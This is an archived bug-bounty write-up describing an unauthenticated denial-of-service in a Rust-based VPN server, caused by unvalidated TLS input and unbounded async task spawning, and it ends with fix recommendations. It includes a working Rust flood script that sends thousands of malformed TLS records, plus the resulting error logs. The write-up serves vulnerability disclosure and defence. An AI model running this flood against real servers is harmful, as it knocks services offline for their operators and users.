# How I Crashed a Rust-Based VPN Server With a Malformed TLS Packet

- **Source URL:** https://medium.com/@FufuFaf1/how-i-crashed-a-rust-based-vpn-server-with-a-malformed-tls-packet-1010d1cdb95f?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250905164556/https://medium.com/@FufuFaf1/how-i-crashed-a-rust-based-vpn-server-with-a-malformed-tls-packet-1010d1cdb95f
- **Fetched:** 2026-12-21
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/10149 (id 10149)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# How I Crashed a Rust-Based VPN Server With a Malformed TLS Packet

\## Summary

During a routine analysis of a Rust-based VPN server implementation, I discovered a vulnerability that allowed unauthenticated clients to crash the server by sending malformed TLS records. This led to fatal errors from the TLS backend (WolfSSL), and eventually a full segmentation fault. The issue stemmed not from the TLS library itself, but from the application’s failure to validate untrusted input and its unsafe async task design.

The result was a critical unauthenticated **denial-of-service (DoS)** affecting availability.

\## Root Cause Analysis

There are two key technical weaknesses involved:

\### 1. **Unvalidated TLS Record Forwarding**

`blablabla-server/src/io/outside/tcp.rs`
Raw TCP input is forwarded directly to the TLS backend (WolfSSL) without pre-validation. When a malformed record (e.g., invalid length or truncated packet) is received, WolfSSL triggers a fatal parse error (\`code: -306\`), which propagates up to the application and forcefully terminates the connection. When repeated at scale, this causes server instability and crashes.

\### 2. **Unbounded Async Task Spawning via CodecTicker**

In the file:

`blablabla-server/src/core/codec_ticker.rs`
The CodecTicker implementation includes the following function:

```
pub fn schedule(&self, d: Duration, request_id: u64) {
    let sender = self.0.clone();
    tokio::spawn(async move {
        tokio::time::sleep(d).await;
        let _ = sender.send(request_id);
    });
}
```
This function spawns a new Tokio task for every scheduled tick — without bounds or queue limits. If an attacker can trigger multiple \`schedule()\` calls (e.g., through rapid malformed TLS connections), this design enables uncontrolled task growth, potentially leading to resource exhaustion and contributing to the eventual crash.

\## Proof of Concept (Exploit)

The following Rust script opens thousands of TCP connections and sends malformed TLS records to the server:

```
use std::net::TcpStream;
use std::io::Write;
use std::thread;
use std::time::Duration;
const HOST: &str = "127.0.0.1";
const PORT: u16 = 27690;
fn main() {
    for _ in 0..10_000 {
        thread::spawn(move || {
            if let Ok(mut stream) = TcpStream::connect((HOST, PORT)) {
                let payload = b"\x16\x03\x01\xFF\xFFAAAAAA"; // malformed TLS header
                let _ = stream.write(payload);
            }
        });
        thread::sleep(Duration::from_micros(100)); // slow flood
    }
    println!("Flood complete.");
}
```
When this script is executed, the server begins logging errors such as:

```
WolfSSL Error: Fatal: code: -306, what: parse error on header
Connection closed: Outside data fatal error
```
After sustained flooding, the server process terminates with a **segmentation fault**.

\## Impact

- Remote, unauthenticated denial of service.
- Full termination of server process (segfault).
- TLS backend overwhelmed via malformed packets.
- Async system abused through task spawning without bounds.

\## Recommendations

1\. **Validate all TLS input** before forwarding it to the TLS library.

2. **Add bounds** to the async tick scheduler (CodecTicker) — e.g., use a \`mpsc::channel(n) instead of \`unbounded\_channel()\`.

3. Avoid spawning a new task per schedule — consider a shared task loop or delay wheel.

4. Implement IP-based **rate-limiting** and **connection throttling** for handshake failures.

— -

\## Conclusion

This vulnerability didn’t originate from the TLS library itself, but from how the application trusted and forwarded input without validation. Combined with unsafe async logic, this created a clear denial-of-service risk that was easy to exploit but potentially disruptive in production deployments.

Even in modern, memory-safe languages like Rust — **input validation and resource control remain essential** for security.
